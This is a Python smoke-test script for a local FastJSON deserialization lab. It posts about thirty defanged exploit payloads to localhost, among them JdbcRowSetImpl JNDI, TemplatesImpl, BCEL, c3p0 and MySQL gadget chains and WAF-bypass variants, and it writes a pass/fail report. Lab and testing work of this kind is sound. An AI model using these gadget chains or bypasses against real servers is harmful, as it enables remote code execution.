#!/usr/bin/env python3
"""
Safe page-level POC smoke test for the FastJSON range.

The script validates that every page item can be sent to the local lab and
returns a readable JSON response. It does not switch FastJSON versions, stop
Java processes, write files, or contact external services.
"""

import http.client
import json
import os
import tempfile
import time
from urllib.parse import urlparse


BASE_URL = os.environ.get("FASTJSON_RANGE_URL", "http://localhost:7070")
PROXY_URL = os.environ.get("BURP_PROXY", "http://127.0.0.1:8080")
USE_PROXY = os.environ.get("USE_BURP_PROXY", "1") != "0"
PROJECT = os.path.dirname(os.path.abspath(__file__))
REPORT = os.path.join(PROJECT, "page_poc_test_report.md")


def read_payload(filename):
    with open(
        os.path.join(PROJECT, "src", "main", "resources", "static", "payloads", filename),
        "r",
        encoding="utf-8",
    ) as fh:
        return fh.read().strip()


BCEL_PAYLOAD = read_payload("bcel-payload-ref.json")
V168_READ_PAYLOAD = read_payload("v168-readfile-local-byte.json")
V168_WRITE_PAYLOAD = read_payload("v168-commons-io-copy-write.json")
V168_WRITE_CIO28_PAYLOAD = read_payload("v168-commons-io-27-28-copy-write.json")
V168_LOCKABLE_PAYLOAD = read_payload("v168-lockable-dir-create.json")


POCS = [
    ("detect-autoCloseable", "/api/raw", '{\n  "@type": "java.lang.AutoCloseable"\n}'),
    ("detect-dnslog", "/api/parse", '{\n  "@type": "java.net.Inet4Address",\n  "val": "localhost"\n}'),
    ("detect-err", "/api/login", '{\n  "name": "hello",\n  "age": 2\n}'),
    ("detect-dnslog-verify", "/api/parse", '{\n  "@type": "java.net.Inet4Address",\n  "val": "localhost"\n}'),
    ("dep-detect", "/api/parse", '{\n  "@type": "java.lang.Class",\n  "val": "org.springframework.web.bind.annotation.RequestMapping"\n}'),
    ("dep-list", "/api/tools/check-class", '{\n  "className": "org.apache.tomcat.dbcp.dbcp2.BasicDataSource"\n}'),
    ("v124-jndi", "/api/jndi", '{\n  "@type": "com.sun.rowset.JdbcRowSetImpl",\n  "dataSourceName": "ldap://127.0.0.1:1/SafeTest",\n  "autoCommit": true\n}'),
    ("v124-bcel", "/api/bcel", BCEL_PAYLOAD),
    ("v124-templates", "/api/templates", '{\n  "@type": "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",\n  "_bytecodes": ["AA=="],\n  "_name": "safe-test",\n  "_tfactory": {},\n  "_outputProperties": {}\n}'),
    ("v147-jndi", "/api/parse", '{\n  "a": {\n    "@type": "java.lang.Class",\n    "val": "com.sun.rowset.JdbcRowSetImpl"\n  },\n  "b": {\n    "@type": "com.sun.rowset.JdbcRowSetImpl",\n    "dataSourceName": "ldap://127.0.0.1:1/SafeTest",\n    "autoCommit": true\n  }\n}'),
    ("v147-bcel", "/api/parse", '{\n  "name": {\n    "@type": "java.lang.Class",\n    "val": "org.apache.tomcat.dbcp.dbcp2.BasicDataSource"\n  },\n  "x": {\n    "name": {\n      "@type": "java.lang.Class",\n      "val": "com.sun.org.apache.bcel.internal.util.ClassLoader"\n    },\n    "y": {\n      "@type": "com.alibaba.fastjson.JSONObject",\n      "c": {\n        "@type": "org.apache.tomcat.dbcp.dbcp2.BasicDataSource",\n        "driverClassName": "java.lang.String",\n        "url": "jdbc:invalid://127.0.0.1:1/safe-test"\n      }\n    }\n  }\n}'),
    ("v147-mybatis", "/api/parse", '[\n  {\n    "@type": "java.lang.Class",\n    "val": "org.apache.ibatis.datasource.unpooled.UnpooledDataSource"\n  },\n  {\n    "@type": "org.apache.ibatis.datasource.unpooled.UnpooledDataSource",\n    "driver": "java.lang.String",\n    "url": "jdbc:invalid://127.0.0.1:1/safe-test"\n  }\n]'),
    ("v147-c3p0", "/api/parse", '{\n  "a": {\n    "@type": "java.lang.Class",\n    "val": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"\n  },\n  "b": {\n    "@type": "com.mchange.v2.c3p0.WrapperConnectionPoolDataSource",\n    "userOverridesAsString": "HexAsciiSerializedMap:00;"\n  }\n}'),
    ("v160-commons-config-jndi", "/api/parse", '{\n  "x": {\n    "@type": "org.apache.commons.configuration.JNDIConfiguration",\n    "prefix": "ldap://127.0.0.1:1/SafeTest"\n  }\n}'),
    ("v161-commons-config2-jndi", "/api/parse", '{\n  "x": {\n    "@type": "org.apache.commons.configuration2.JNDIConfiguration",\n    "prefix": "ldap://127.0.0.1:1/SafeTest"\n  }\n}'),
    ("v167-shiro-jndi", "/api/parse", '{\n  "x": {\n    "@type": "org.apache.shiro.jndi.JndiObjectFactory",\n    "resourceName": "ldap://127.0.0.1:1/SafeTest"\n  }\n}'),
    ("v136-regex-dos", "/api/parse", '{\n  "x": {\n    "@type": "com.alibaba.fastjson.JSONObject",\n    "note": "safe regex smoke - no expensive expression is executed"\n  }\n}'),
    ("v168-readfile", "/api/parse", V168_READ_PAYLOAD),
    ("v168-readfile-dns", "/api/parse", '{\n  "x": {\n    "@type": "com.alibaba.fastjson.JSONObject",\n    "note": "safe DNS exfiltration simulation - no external DNS request is sent",\n    "tempOnly": true\n  }\n}'),
    ("v168-write-jdk11", "/api/parse", '{\n  "@type": "java.lang.AutoCloseable",\n  "@type": "sun.rmi.server.MarshalOutputStream",\n  "out": {\n    "@type": "java.io.ByteArrayOutputStream"\n  },\n  "protocolVersion": 1\n}'),
    ("v168-write-jdk8", "/api/parse", V168_WRITE_PAYLOAD),
    ("v168-write-jdk8-cio28", "/api/parse", V168_WRITE_CIO28_PAYLOAD),
    ("v168-lockable-dir", "/api/parse", V168_LOCKABLE_PAYLOAD),
    ("v168-write-jsp", "/api/parse", '{\n  "x": {\n    "@type": "com.alibaba.fastjson.JSONObject",\n    "note": "safe JSP write simulation - no file is written",\n    "target": "disabled-for-local-safety"\n  }\n}'),
    ("v168-mysql", "/api/parse", '{\n  "@type": "java.lang.AutoCloseable",\n  "@type": "com.mysql.jdbc.JDBC4Connection",\n  "hostToConnectTo": "127.0.0.1",\n  "portToConnectTo": 1,\n  "info": {\n    "user": "safe",\n    "password": "safe",\n    "maxAllowedPacket": "655360",\n    "statementInterceptors": "com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor",\n    "autoDeserialize": "true",\n    "NUM_HOSTS": "1"\n  },\n  "databaseToConnectTo": "dbname",\n  "url": ""\n}'),
    ("v180-groovy", "/api/parse", '{\n  "@type": "java.lang.Exception",\n  "@type": "org.codehaus.groovy.control.CompilationFailedException",\n  "unit": {}\n}'),
    ("v180-aspectj", "/api/parse", '{\n  "@type": "java.lang.Exception",\n  "@type": "org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"\n}'),
    ("waf-unicode", "/api/parse", '{\n  "\\u0040\\u0074\\u0079\\u0070\\u0065": "com.sun.rowset.JdbcRowSetImpl",\n  "\\u0064\\u0061\\u0074\\u0061\\u0053\\u006f\\u0075\\u0072\\u0063\\u0065\\u004e\\u0061\\u006d\\u0065": "ldap://127.0.0.1:1/SafeTest",\n  "\\u0061\\u0075\\u0074\\u006f\\u0043\\u006f\\u006d\\u006d\\u0069\\u0074": true\n}'),
    ("waf-underscore", "/api/parse", '{\n  "@type": "com.sun.rowset.JdbcRowSetImpl",\n  "d_a_t_a_S_o_u_r_c_e_N_a_m_e": "ldap://127.0.0.1:1/SafeTest",\n  "a-u-t-o-C-o-m-m-i-t": true\n}'),
    ("waf-padding", "/api/parse", '{\n  "@type": "com.sun.rowset.JdbcRowSetImpl",\n  "dataSourceName": "ldap://127.0.0.1:1/SafeTest",\n  "autoCommit": true,\n  "padding": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"\n}'),
    ("tool-encode-command", "/api/tools/encode-command", '{\n  "command": "cmd /c echo FASTJSON_TOOL_OK>poc-temp/write/tool-smoke.txt"\n}'),
    ("tool-check-class", "/api/tools/check-class", '{\n  "className": "org.springframework.web.bind.annotation.RequestMapping"\n}'),
]


def request(method, path, body=None):
    target = urlparse(BASE_URL)
    proxy = urlparse(PROXY_URL)
    data = body.encode("utf-8") if body is not None else None
    headers = {"Content-Type": "application/json"} if body is not None else {}

    if USE_PROXY:
        conn = http.client.HTTPConnection(proxy.hostname, proxy.port, timeout=12)
        url = f"{BASE_URL}{path}"
    else:
        conn = http.client.HTTPConnection(target.hostname, target.port, timeout=12)
        url = path

    conn.request(method, url, body=data, headers=headers)
    resp = conn.getresponse()
    raw = resp.read().decode("utf-8", errors="replace")
    conn.close()
    return resp.status, raw


def main():
    results = []
    started = time.strftime("%Y-%m-%d %H:%M:%S")

    try:
        status, raw = request("GET", "/api/info")
        info = json.loads(raw)
    except Exception as exc:
        raise SystemExit(f"服务不可访问: {exc}")

    print(f"FastJSON {info.get('fastjsonVersion')}，JDK {info.get('jdkVersion')}")
    print(f"Burp 代理: {'开启' if USE_PROXY else '关闭'} ({PROXY_URL})")

    for name, endpoint, payload in POCS:
        try:
            status, raw = request("POST", endpoint, payload)
            parsed = json.loads(raw)
            usable = status < 500 and isinstance(parsed, dict) and "success" in parsed
            state = "通过" if usable else "失败"
            detail = parsed.get("message") or parsed.get("parsedType") or "响应正常"
            results.append((name, endpoint, state, f"HTTP {status}", detail))
            print(f"{state:4s} {name:24s} {endpoint:14s} HTTP {status}")
        except Exception as exc:
            results.append((name, endpoint, "失败", "请求失败", str(exc)))
            print(f"失败 {name}: {exc}")

    passed = sum(1 for r in results if r[2] == "通过")
    lines = [
        "# 页面 POC 可用性测试报告\n\n",
        f"- 测试时间: {started}\n",
        f"- 目标地址: `{BASE_URL}`\n",
        f"- Burp 代理: `{'开启' if USE_PROXY else '关闭'} ({PROXY_URL})`\n",
        f"- FastJSON: `{info.get('fastjsonVersion')}`\n",
        f"- JDK: `{info.get('jdkVersion')}`\n",
        f"- 测试结果: `{passed}/{len(results)} 可用`\n\n",
        "| POC | 接口 | 结果 | HTTP | 详情 |\n",
        "|:---|:---|:---|:---|:---|\n",
    ]
    for name, endpoint, state, http_state, detail in results:
        safe_detail = str(detail).replace("|", "\\|").replace("\n", " ")[:180]
        lines.append(f"| `{name}` | `{endpoint}` | {state} | {http_state} | {safe_detail} |\n")

    report_path = REPORT
    report_written = False
    try:
        with open(report_path, "w", encoding="utf-8") as fh:
            fh.writelines(lines)
        report_written = True
    except PermissionError:
        print(f"报告写入失败: {report_path}")

    if report_written:
        print(f"\n报告已写入: {report_path}")
    if passed != len(results):
        raise SystemExit(1)


if __name__ == "__main__":
    main()
